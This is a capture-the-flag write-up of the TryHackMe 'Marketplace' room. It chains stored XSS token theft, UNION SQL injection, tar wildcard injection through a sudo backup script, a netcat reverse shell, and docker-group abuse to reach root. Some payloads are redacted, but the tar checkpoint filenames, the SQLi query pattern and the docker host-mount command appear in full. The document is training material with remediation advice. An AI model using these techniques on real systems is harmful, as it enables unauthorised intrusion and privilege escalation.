# The Marketplace Challenge

![Banner](./../IMAGES/marketplace_img.png?raw=true)

**Category:** *Standalone Challenge* | **Section:** *[TryHackMe Challenges](https://tryhackme.com/challenges)* | **Challenge:** *[The Marketplace](https://tryhackme.com/room/marketplace)*

> [!IMPORTANT]
>
> **Working writeup notice:** This was a working and verified writeup at the time of writing on **13 December 2026**. The lab was started on 12 December 2026 and all three flags were recovered by 13 December 2026.
>
> **Spoiler warning:** This writeup documents the full attack chain. Credentials, account names, exact payloads, database identifiers, recovered password values and flags have been redacted.
>
> **Please note:** The target IP address was dynamically allocated by TryHackMe. The assessment was performed from my own Kali Linux VM, hosted in VMware Workstation and connected to the TryHackMe VPN.
>
> The following placeholders are used throughout:
>
> - `<TARGET_IP>` represents the IP address allocated to the target machine.
> - `<TUN0_IP>` represents the IP address assigned to the Kali Linux `tun0` interface.
> - `<REDACTED>` represents credentials, account names, sensitive file contents, exact exploit payloads or other direct challenge giveaways.
> - `THM{....}` represents a redacted TryHackMe flag.
>
> **License:** Unless otherwise stated, all writeups and documentation in this repository are licensed under [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/). Any original scripts or code snippets are provided under the [MIT Licence](https://opensource.org/license/mit/).

## About TryHackMe

This writeup was made possible by the hard work of the TryHackMe team and the wider cyber security community, who continue to create practical and engaging learning environments for aspiring security professionals.

[TryHackMe](https://tryhackme.com/) is an online cyber security training platform that provides hands-on labs covering penetration testing, networking, web application security, privilege escalation, container security and defensive security. Its rooms allow learners to develop practical technical skills within controlled and authorised environments.

## Lab Summary

The Marketplace is a Linux-based web application and privilege escalation challenge. The scenario presents a marketplace platform that, according to its sysadmin Michael, still has a few bugs to iron out. Michael has provided access to an internal development server so that the platform can be tested.

**Room slogan:** Can you take over The Marketplace's infrastructure?

The objective was to take advantage of those bugs, gain an initial foothold through the web application, recover an SSH credential, move horizontally through two system users and achieve root access on the underlying host, capturing three flags along the way:

| Question | Objective | Result |
| --- | --- | --- |
| 1 | Flag 1 (administration panel) | Recovered |
| 2 | Flag 2 (`user.txt`) | Recovered |
| 3 | Flag 3 (`root.txt`) | Recovered |

The successful attack chain involved:

1. Confirming VPN connectivity, routing and local hostname resolution.
2. Enumerating SSH and two HTTP services with RustScan, Nmap and WhatWeb.
3. Discovering web content with four directory brute-forcing tools.
4. Registering a regular application account and enumerating authenticated functionality.
5. Confirming HTML injection in listing descriptions with a benign payload.
6. Deploying a stored XSS payload that exfiltrated a session token to a local listener.
7. Triggering an administrator review of the malicious listing through the report feature.
8. Decoding the captured JWT and swapping the browser cookie to reach the administration panel.
9. Recovering Flag 1 from the administration panel.
10. Identifying and exploiting SQL injection in an administration panel query parameter.
11. Dumping the private messages table and recovering an SSH password.
12. Authenticating over SSH as the user and reading Flag 2 from `user.txt`.
13. Discovering an overly generous sudoers entry permitting a backup script as another user.
14. Exploiting a tar wildcard injection, diagnosing three separate failure modes before achieving execution.
15. Obtaining a genuine shell as the second user, complete with docker group membership.
16. Abusing the docker group to mount the host filesystem and recover Flag 3 as root.

Confirmed lab details used during the walkthrough:

```text
Target IP: <TARGET_IP>
Kali tun0 IP: <TUN0_IP>
Attacker working directory: /root/VK/marketplace/
Local hostname: marketplace.thm
Virtualisation: VMware Workstation
Attacker operating system: Kali Linux
Shell user: root
Application URL: http://marketplace.thm/
```

The commands were executed as root in the Kali Linux VM. The target was added to the local hosts file:

```bash
echo "<TARGET_IP> marketplace.thm" | sudo tee -a /etc/hosts
```

VPN routing, tunnel addressing, hostname resolution and connectivity were verified using:

```bash
ip route get <TARGET_IP>
ip -br address show tun0
getent hosts marketplace.thm
ping -c 4 marketplace.thm
```

The relevant route was:

```text
<TARGET_IP> via <REDACTED> dev tun0 src <TUN0_IP>
```

The tunnel interface was up, the hostname resolved to the correct target and all four ICMP echo requests received replies with 0% packet loss.

> [!TIP]
>
> When using your own Kali Linux VM, `/etc/hosts` is especially important for TryHackMe challenges. Some rooms rely on hostname-based routing, virtual hosts, redirects, cookies or application logic that may not work correctly when the expected hostname is missing.
>
> Over time, the file can become clogged with entries from previous rooms. It is advantageous to keep it clear, tidy and focused on the challenge currently being worked. Stale or duplicate mappings can point tools at the wrong machine - and recycled IPs can point them at someone else's lab entirely.
>
> Preserve essential system entries such as `localhost`. Only remove obsolete challenge-specific entries.

The file can be reviewed with:

```bash
cat /etc/hosts
```

An old mapping for `marketplace.thm` can be removed with:

```bash
sudo sed -i '/marketplace\.thm/d' /etc/hosts
```

The current target can then be added again using the newly allocated `<TARGET_IP>`. A neglected hosts file eventually becomes DNS archaeology - every layer tells a story, but not necessarily the one you are currently working on.

## Tools Used

The principal tools and utilities used during the challenge were:

- `ip`, `ip route` and `ping` for confirming VPN routing, the `tun0` address and target reachability.
- `getent` for validating local hostname resolution.
- RustScan for rapid TCP port discovery, feeding results to Nmap.
- Nmap for service detection and default script enumeration.
- WhatWeb for identifying web technologies.
- Dirsearch, Gobuster, Feroxbuster and FFUF for web content discovery.
- `curl` for retrieving page source, the registration form and `robots.txt`.
- Firefox and its Developer Tools (Storage tab) for application exploration and cookie manipulation.
- Python 3 `http.server` as a listener to capture an exfiltrated session token.
- `base64` for manually decoding the captured JWT.
- `echo`, `touch` and `rm` for crafting and cleaning up tar wildcard injection files.
- `chmod` for correcting archive permissions during privilege escalation.
- OpenSSH for remote access with recovered credentials.
- Netcat (`nc`) for capturing the reverse shell as the second user.
- `python3` (pty) for upgrading the raw shell to an interactive TTY.
- Docker CLI for container enumeration and mounting the host filesystem.
- Standard Linux utilities (`ls`, `cat`, `id`, `sudo`, `chroot`) for enumeration and exploitation.

Click [Tools Commonly Used](https://github.com/Valikahn/TryHackMe-Standalone-Challenge#tools-commonly-used) to return to the repository README. The `Tools Commonly Used` section contains links to tools used throughout the pathway.

## Initial Enumeration

### Port and Service Discovery

A rapid RustScan scan was performed, chaining into Nmap for service detection and default scripts:

```bash
rustscan -a <TARGET_IP> --ulimit 5000 -- -sC -sV -Pn
```

Relevant output:

```text
Open <TARGET_IP>:22
Open <TARGET_IP>:80
Open <TARGET_IP>:32768

PORT      STATE    SERVICE REASON         VERSION
22/tcp    filtered ssh     no-response
80/tcp    filtered http    no-response
32768/tcp open     http    syn-ack ttl 61 Node.js (Express middleware)
| http-methods:
|_ Supported Methods: GET
```

RustScan reported all three ports as open during discovery. The chained Nmap pass displayed SSH and HTTP as filtered, which was a quirk of the batched script scan rather than a closed service - all three ports were confirmed reachable through subsequent interaction.

| Port | Service | Relevance |
| --- | --- | --- |
| 22 | SSH | Later targeted with recovered credentials |
| 80 | HTTP | Main web application behind nginx |
| 32768 | HTTP | Node.js Express middleware - unexplained at this stage |

### Web Technology Identification

WhatWeb identified the technologies in use on both HTTP services:

```bash
whatweb -a 3 marketplace.thm/
whatweb -a 3 marketplace.thm:32768
```

Relevant observations included:

```text
Port 80:  nginx 1.19.2, X-Powered-By[Express], Title[The Marketplace]
Port 32768: X-Powered-By[Express], Title[The Marketplace]
```

Port 80 served **nginx 1.19.2** in front of an **Express (Node.js)** application, and port 32768 served the same Express application directly, with nginx acting as a reverse proxy. Both published the same application but no more insight was available yet.

### Content Discovery

Web content discovery was performed with four tools to cross-validate findings:

```bash
dirsearch -u marketplace.thm/
```

```bash
gobuster dir -u http://marketplace.thm/ \
  -w /usr/share/wordlists/dirb/big.txt \
  -H "User-Agent: Mozilla/1.0"
```

```bash
feroxbuster -u http://marketplace.thm/ \
  -w /usr/share/wordlists/dirb/big.txt \
  -x php,txt,html,py \
  -t 50 \
  -k \
  -C 404 \
  --redirects
```

```bash
ffuf -u 'http://marketplace.thm/FUZZ' \
  -w /usr/share/wordlists/dirb/big.txt \
  -mc all \
  -t 100 \
  -ic \
  -fc 404 \
  -e .php,.txt,.html,.py
```

The combined findings were:

| Path | Status | Meaning |
| --- | --- | --- |
| `/` | 200 | Homepage with item listings |
| `/login`, `/signup` | 200 | Authentication |
| `/admin` | 403 | Exists - admin access control to defeat |
| `/new`, `/messages` | 302 -> /login | Authenticated-only features |
| `/item/1`, `/item/2` | 200 | Public listing pages |
| `/robots.txt` | 200 | Contains `Disallow: /admin` |

The `robots.txt` file was retrieved with `curl`:

```text
User-agent: *
Disallow: /admin
```

The robots file politely confirmed what brute-forcing had already found: `/admin` exists and is deliberately kept out of sight.

## Exploits

### Question 1 - Flag 1 - Stored Cross-Site Scripting and Session Hijacking

#### Enumerating the Authenticated Application

The signup page source was first inspected with `curl` to identify the expected POST fields:

```bash
curl -s http://marketplace.thm/signup
```

The form contained only `username` and `password` inputs. An account was registered and logged in through Firefox, after which the navigation bar revealed two new authenticated features: creating listings (`/new`) and private messages (`/messages`). Browsing an existing listing showed a page structure containing the item title, an image, the publisher, the description, and two links: **Contact the listing author** and **Report listing to admins**.

The report feature was the important discovery. Reporting a listing causes an administrator to view the reported content, which makes any unsanitised listing field an ideal delivery channel for a stored payload aimed at a privileged session.

#### Confirming HTML Injection

The listing description field was probed with a benign bold-tag payload surrounded by plain text. The text rendered in bold on the resulting listing page, confirming that user-supplied descriptions were inserted into the page without output encoding. File uploads were disabled by the application, which narrowed the testing focus to the text fields.

#### Delivering the Payload

A Python listener was started on the Kali VM to receive any exfiltrated data:

```bash
python3 -m http.server 9001 --bind <TUN0_IP>
```

A new listing was created whose description contained a small inline script. The purpose of the script was to run in the viewer's browser and transmit their session token to the listener as part of a URL query string. The exact payload has been redacted as a direct challenge giveaway.

The listing was then reported to the administrators. Within a minute, two callbacks arrived at the listener - one from the Kali VM itself (a self-test visit) and one from `<TARGET_IP>`, carrying the reviewing administrator's session token:

```text
<TUN0_IP> - - [12/Dec/2026 18:35:56] "GET /?cookie=token=<REDACTED> HTTP/1.1" 200 -
<TARGET_IP> - - [12/Dec/2026 18:36:40] "GET /?cookie=token=<REDACTED> HTTP/1.1" 200 -
```

The second request originated from the target itself, confirming that the administrator review had executed the payload in a privileged session.

#### Decoding the Captured JWT

The captured token was a JWT: three dot-separated Base64-encoded segments. The middle segment was decoded locally with `base64` to verify what had been captured:

```bash
echo <REDACTED> | base64 -d
```

```text
{"userId":<REDACTED>,"username":"<REDACTED>","admin":true,"iat":<REDACTED>}
```

The `admin` claim confirmed the captured session belonged to an administrator. Base64 is a representation, not encryption; no password cracking or cryptographic attack was required.

#### Reaching the Administration Panel

The browser's `token` cookie was replaced with the captured value through the Firefox Developer Tools Storage tab. The administration panel at `/admin` - previously a `403` - opened successfully, revealing the user listing and the first flag. The panel listed four accounts, including the automated system account, two administrators and the freshly registered testing account.

#### Flag 1 - Discovered First

```text
THM{....}
```

The flag was recovered from the administration panel user listing in the running lab.

### Question 2 - Flag 2 - SQL Injection to SSH Access (user.txt)

#### Identifying the Injection Point

Each user page in the administration panel was driven by a `?user=N` query parameter. The parameter was probed with a single quote:

```text
http://marketplace.thm/admin?user=<REDACTED>'
```

The application returned a raw database parse error:

```text
Error: ER_PARSE_ERROR: You have an error in your SQL syntax;
check the manual that corresponds to your MySQL server version
for the right syntax to use near "" at line 1
```

Verbose error output confirmed the value was concatenated directly into the query. An arithmetic probe was also attempted, but the browser's encoding of the operator interfered with the test; the apostrophe test was sufficient evidence on its own.

#### Developing the UNION Injection

The column count was established with a UNION placeholder query. Four columns were accepted, and the placeholders rendered in the page identified which column positions displayed in the username and ID fields. This is the standard first step: a UNION SELECT must match the original query's column count exactly.

The private messages table was then dumped by replacing a placeholder with a concatenation aggregate and specifying the messages table:

```text
http://marketplace.thm/admin?user=0 union select 1,group_concat(<REDACTED>),3,4 from <REDACTED>-- -
```

The dump exposed private correspondence between accounts, including an automated password-reset message: an SSH password in plaintext, redacted here as `<REDACTED>`. No hash cracking or wordlist was required.

#### Identifying the Recipient

The message text did not identify its recipient, so the sender and receiver identifier columns of the same table were concatenated:

```text
http://marketplace.thm/admin?user=0 union select 1,group_concat(<REDACTED>,':',<REDACTED>),3,4 from <REDACTED>-- -
```

```text
User 1:3,1:4,1:4
```

The password message was sent by the automated system account (identifier 1) to the user identified in the panel whose flag file sat in their home directory. The `1:4` pairs were the automated report acknowledgements the system had sent to my own account during the XSS stage - a souvenir of the earlier fishing trip.

#### Authenticating Over SSH

The recovered password was used over SSH:

```bash
ssh <REDACTED>@<TARGET_IP>
```

The first attempt was rejected because a single character was mistyped from the recovered value. Recovered credentials are case-sensitive and hostile to fat-fingering; typing the value carefully succeeded. The user flag was then read from the home directory:

```bash
ls
cat user.txt
```

#### Flag 2 - Discovered Second

```text
THM{....}
```

The flag was submitted and accepted by TryHackMe.

### Question 3 - Flag 3 - Privilege Escalation to Root (root.txt)

#### Enumerating Sudo Permissions

A direct `sudo -i` attempt was denied, which indicated that sudo rights were scoped to specific commands rather than absent. The whitelist was then enumerated:

```bash
sudo -l
```

```text
User <REDACTED> may run the following commands on the-marketplace:
    (michael) NOPASSWD: /opt/backups/backup.sh
```

The user may run the backup script as the user michael, without a password. Michael is a higher-privileged account, and the script itself was the next item to examine:

```bash
cat /opt/backups/backup.sh
```

```bash
#!/bin/bash
echo "Backing up files...";
tar cf /opt/backups/backup.tar *
```

The unquoted `*` glob makes tar consume any file in the invoking directory as a potential argument - including filenames crafted to look like tar command-line options. This is the classic tar wildcard injection condition.

#### Preparing the Wildcard Injection

Three crafted entries were placed in a writable working directory. Their purpose was:

| Crafted file / payload | Purpose |
| --- | --- |
| `shell.sh` | Payload executed by tar's checkpoint action, running as michael |
| `--checkpoint=1` | Filename consumed by tar as a checkpoint option |
| `--checkpoint-action=exec=sh shell.sh` | Filename consumed by tar; executes shell.sh at the checkpoint |

The first `shell.sh` payload was a one-line script whose purpose was to copy `/bin/bash` to a temporary path and set the SUID bit on the copy, so the binary would execute as its owner (michael). The complete script is intentionally not published; its purpose is documented here.

#### Diagnosing Three Failure Modes

The first trigger attempt failed:

```bash
sudo -u michael /opt/backups/backup.sh
```

```text
Backing up files...
tar: /opt/backups/backup.tar: Cannot open: Permission denied
tar: Error is not recoverable: exiting now
```

The archive directory was then inspected:

```bash
ls -la /opt/backups/
```

This revealed that the archive was owned by the invoking user (mode 644), so michael could not open it for writing. Since the invoking user owned the archive, its permissions were widened:

```bash
chmod 777 /opt/backups/backup.tar
```

Two further failure modes were diagnosed along the way:

1. `Multiple archive files require '-M' option` - a filename crafted to redirect tar's output archive conflicted with the script's built-in archive path. A filename containing `/` also cannot be created, so this approach was abandoned.
2. `You may not specify more than one '-Acdtrux' option` - a leftover filename crafted as a list-mode option conflicted with the script's create operation; the file was removed.

Each error was resolved purely by reading its message and adjusting one element at a time.

#### Achieving Execution as Michael

With the trap clean, the trigger succeeded:

```bash
sudo -u michael /opt/backups/backup.sh
```

Tar complained that it could not read the root-owned private directories in the working directory, but the checkpoint had already fired by the time those non-fatal errors appeared:

```bash
ls -l /tmp/bash
```

```text
-rwsr-xr-x 1 michael michael <REDACTED> /tmp/bash
```

The SUID bash gave an elevated shell - but with an important subtlety:

```text
uid=<REDACTED> gid=<REDACTED> euid=<REDACTED>(michael) groups=<REDACTED>
```

SUID grants only an effective user ID, not group memberships. The session still carried the original user's groups, and the next stage depended on michael's group rights.

#### Obtaining a Genuine Michael Shell

The payload was repacked as a full reverse shell instead: a short script based on a named pipe (`mkfifo`) that connects an interactive shell back to a netcat listener on the Kali VM. The complete one-liner is not published; its purpose was to receive a shell carrying michael's complete identity, groups included.

The listener was started on the Kali VM:

```bash
nc -lvnp 9002
```

The backup script was triggered once more, and the listener received a connection from `<TARGET_IP>`:

```text
$ id
uid=<REDACTED>(michael) gid=<REDACTED>(michael) groups=<REDACTED>(michael),999(docker)
```

The raw shell was upgraded to an interactive TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

#### Docker Group Abuse and Host Takeover

Membership in the docker group is effectively root-equivalent, because the Docker daemon runs as root and trusts group members. Container enumeration exposed the entire infrastructure - and explained port 32768 from the initial scan, which was the published port of the application container behind nginx:

```bash
docker ps
```

```text
CONTAINER ID   IMAGE              PORTS
<REDACTED>     nginx              0.0.0.0:80->80/tcp
<REDACTED>     <REDACTED>         0.0.0.0:32768->3000/tcp
<REDACTED>     mysql              3306/tcp, 33060/tcp (internal)
```

The whole server was a Docker Compose stack: nginx reverse proxy, the Express application and a MySQL database. The locally available images were checked:

```bash
docker images
```

A lightweight Alpine image (approximately 5.57 MB) was already present on the host, so no download was required. The host's root filesystem was mounted into a fresh container and chrooted into:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

`-v /:/mnt` mounts the host's entire root filesystem inside the container, and `chroot /mnt sh` enters it, so paths such as `/root` refer to the host's real directories. The new shell showed root privileges:

```text
# id
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),...
```

The final flag was then read:

```bash
cat /root/root.txt
```

#### Flag 3 - Discovered Third

```text
THM{....}
```

The final flag was recovered as root from the underlying host, completing the takeover of The Marketplace's infrastructure.

### Custom Scripts and Payloads - Documentation Summary

No standalone `.py` or `.sh` file was created on the Kali VM. The custom payloads were short, transient files created and removed on the target, or inline scripts in listing descriptions. They are documented here by purpose rather than published in full:

| Payload | Location | Purpose | Observed result |
| --- | --- | --- | --- |
| XSS listing description | Target web application | Transmit the viewer's session token to the local listener when the listing page loaded | Administrator token captured |
| `shell.sh` (first version) | Target `/tmp` | Copy `/bin/bash` to a temporary path and set the SUID bit when executed by tar's checkpoint action | SUID bash planted as michael |
| Trap filenames | Target `/tmp` | Filenames crafted to be consumed by tar as checkpoint and checkpoint-action options | Payload execution as michael |
| `shell.sh` (second version) | Target `/tmp` | FIFO-based netcat reverse shell for a full michael identity, groups included | Genuine michael shell received |
| Python `http.server` listener | Kali VM | Receive exfiltrated session tokens as URL query strings | Two callbacks logged |

## Full Attack Chain Recap

### 1. VPN and Hostname Preparation

The allocated target and `tun0` addresses were confirmed. The hostname `marketplace.thm` was mapped to `<TARGET_IP>` in `/etc/hosts`. Routing, local resolution and ICMP connectivity were verified before scanning.

### 2. Service Discovery

RustScan and Nmap identified SSH, the nginx-fronted web application on port 80, and a Node.js Express service on the unusual high port 32768.

### 3. Technology and Content Discovery

WhatWeb fingerprinted nginx and Express. Dirsearch, Gobuster, Feroxbuster and FFUF discovered the authentication, listing, messaging and administration routes, and `robots.txt` confirmed the hidden `/admin` endpoint.

### 4. Account Registration and Functionality Enumeration

A regular account was registered after inspecting the signup form with `curl`. The listing pages and the report-to-administrators feature were identified as the delivery mechanism for privileged content views.

### 5. HTML Injection Confirmation

A benign bold-tag payload in a listing description rendered in bold, confirming unsanitised output.

### 6. Stored XSS Delivery

A payload-bearing listing was created and reported. A Python listener on the Kali VM captured the reviewing administrator's session token as a URL query string.

### 7. JWT Decoding and Cookie Swap

The captured JWT was decoded locally with `base64`, revealing the administrator claim. The browser's `token` cookie was replaced and the previously forbidden administration panel opened.

### 8. First Flag

The first flag was displayed in the administration panel user listing.

```text
THM{....}
```

### 9. SQL Injection in the Administration Panel

A single-quote probe on the `?user=` parameter returned a raw database parse error. A four-column UNION SELECT was developed and the placeholder positions mapped.

### 10. Messages Table Dump

The private messages table was dumped through the UNION query, revealing an automated message containing an SSH password in plaintext. Sender and receiver columns identified the recipient.

### 11. SSH Access and Second Flag

The recovered password authenticated over SSH after careful retyping. `user.txt` in the home directory provided the second flag.

```text
THM{....}
```

### 12. Sudoers Enumeration

A direct `sudo -i` attempt was denied. `sudo -l` revealed the backup script could be run as michael without a password, and the script contained an unquoted tar wildcard.

### 13. Wildcard Injection Preparation

Checkpoint filenames and a `shell.sh` payload were planted in a writable directory.

### 14. Failure Diagnosis and Correction

Three distinct tar failures - a permission-denied archive, a conflicting archive option and a conflicting operation option - were each diagnosed from their error messages and corrected one at a time, including widening the archive permissions with `chmod`.

### 15. Execution as Michael

The checkpoint fired and the SUID bash was planted. Recognising that SUID does not carry group memberships, the payload was repacked as a FIFO-based netcat reverse shell, delivering a genuine michael session complete with docker group membership.

### 16. Docker Group Abuse and Final Flag

Container enumeration revealed the three-container Compose stack and explained port 32768. Mounting the host filesystem into an Alpine container with `chroot` yielded root, and `root.txt` provided the final flag.

```text
THM{....}
```

### 17. Completed Flag Order

The answers were collected in the same order as the challenge questions:

```text
1. Administration panel: THM{....}
2. user.txt: THM{....}
3. root.txt: THM{....}
```

## Key Lessons

The Marketplace demonstrated how several weaknesses can be chained into a complete compromise:

- Confirm VPN routing and hostname resolution before investigating application behaviour.
- Keep `/etc/hosts` tidy and limited to the active TryHackMe room.
- Notification workflows guarantee that a privileged user will view attacker-supplied content; any unsanitised input field then becomes a stored XSS launchpad.
- Verbose error messages help attackers: a raw SQL parse error confirmed the injection point instantly.
- Session tokens carried in cookies must be treated as credentials; where possible, apply `HttpOnly` and rotate sessions.
- Placing an administrator JWT in reach of a scriptable viewer session converts a low-privilege account into full administrative access.
- SQL queries must never be built by concatenating untrusted input.
- Credentials must never be stored or transmitted in plaintext, and especially never sent through an application's own messaging feature.
- Recovered credentials are case-sensitive; a rejected credential should be retyped carefully before assuming it is wrong.
- SUID grants only an effective user ID, not group memberships. Understanding why an escalation technique falls short teaches as much as the technique itself.
- During exploitation, error messages are a diagnostic gift: three distinct tar failures were each resolved purely from the error text.
- An overly generous sudoers entry turns a maintenance script into a lateral movement path.
- Unquoted wildcards in privileged scripts are command-line injection surfaces.
- Membership in the docker group should be treated as equivalent to handing out the root password.
- A reverse proxy hides a containerised application, but the published high port in the initial scan hinted at the underlying architecture.
- Record what was actually observed and distinguish it from conclusions that were not independently verified.

The central lesson was not any one vulnerability. The compromise succeeded because unsanitised output, broken access control, SQL injection, plaintext credentials, a wildcard sudo script and docker group membership were chained together. Each flaw opened the route to the next - which is exactly how real-world intrusions tend to look.

## Remediation Notes

### Web Application and Cross-Site Scripting

- Output-encode all user-supplied content, including listing titles, descriptions, usernames and message fields.
- Implement a Content-Security Policy that limits script execution origins.
- Notify administrators of reports without rendering attacker-controlled content in privileged sessions, such as through a sanitised preview.
- Disabling file uploads while leaving text fields unescaped is not defence in depth.
- Review every feature that guarantees a privileged user will view user-generated content.

### Session and Access Control

- Apply `HttpOnly`, `Secure` and `SameSite` attributes to session cookies.
- Regenerate session identifiers on privilege changes and expire sessions promptly.
- Never trust a client-presented role or session token without server-side verification, and ensure stolen tokens expire quickly.
- Log and alert on impossible travel, rapid privilege changes and unusual administrative access patterns.

### SQL Injection Prevention

- Use parameterised queries or prepared statements for all database operations.
- Return generic error messages to clients; raw database parse errors confirm injection points for attackers.
- Apply input validation according to expected type and format.
- Restrict the application's database account to the minimum required tables and columns.
- Monitor and alert on SQL syntax errors and suspicious query patterns.

### Password and Credential Handling

- Never store or transmit passwords in plaintext.
- Do not deliver password resets through an application feature that is itself vulnerable to data exposure.
- Enforce unique credentials per service and screen new passwords against breached-password lists.
- Apply rate limiting and monitoring to authentication endpoints.

### Sudo and Backup Script Hardening

- Prune sudoers entries to the minimum necessary commands; a backup task should not run interactively as another user.
- Remove `NOPASSWD` grants where authentication is operationally feasible.
- Rewrite backup scripts with explicit paths and no unquoted wildcards.
- Have the archive written to a correctly owned, per-service location rather than a shared file.
- Review file ownership of scripts and their output paths as part of deployment hygiene.

### Docker and Container Security

- Restrict docker group membership to required service accounts only; treat membership as root-equivalent.
- Protect the Docker socket, or use rootless Docker or a container runtime sandbox.
- Avoid mounting host filesystems into containers except where strictly required.
- Segment application containers from management systems and internal services.
- Monitor container creation, image use and unexpected volume mounts.

### Logging and Detection

- Log listing reports and administrator views of reported content.
- Alert on session tokens that change privileges without a matching authentication event.
- Detect SQL metacharacters and UNION syntax in query parameters.
- Monitor unusual sudo invocations, archive permission changes and checkpoint-style filenames in writable directories.
- Retain sufficient logs to reconstruct a complete attack chain.

### Operational Hygiene

- Keep `/etc/hosts` limited to mappings required for the active room and remove stale challenge entries after completion.
- Record the current target IP, local hostname and `tun0` address at the start of each lab.
- Maintain a separate working directory for each room and store scan output for reference.
- Remove planted payloads, SUID binaries, reverse shells and temporary archives when the room is complete.
- Redact credentials, account names, exact payloads, IP addresses and flags before publishing a writeup.

## Disclaimer

This writeup is intended solely for education, training and documentation of an authorised TryHackMe lab.

All tools, commands, payloads and post-exploitation techniques described here were used within a controlled environment provided by TryHackMe. Permission to interact with the target was granted by the platform owner and operator as part of the room.

The tools and methods documented in this walkthrough represent one successful approach. They are not the only possible techniques, and alternative tools or workflows may produce the same result.

Never test, scan, exploit or access a system without clear and explicit authorisation from its owner.

---
[!["Buy Me A Coffee"](https://www.buymeacoffee.com/assets/img/custom_images/orange_img.png)](https://buymeacoffee.com/v4l1k4hn)  

**Powered on ☕ made with ❤️ by [V4L1K4HN](https://tryhackme.com/p/V4L1K4HN)**  
⭐ If this project is useful, consider starring it on GitHub.
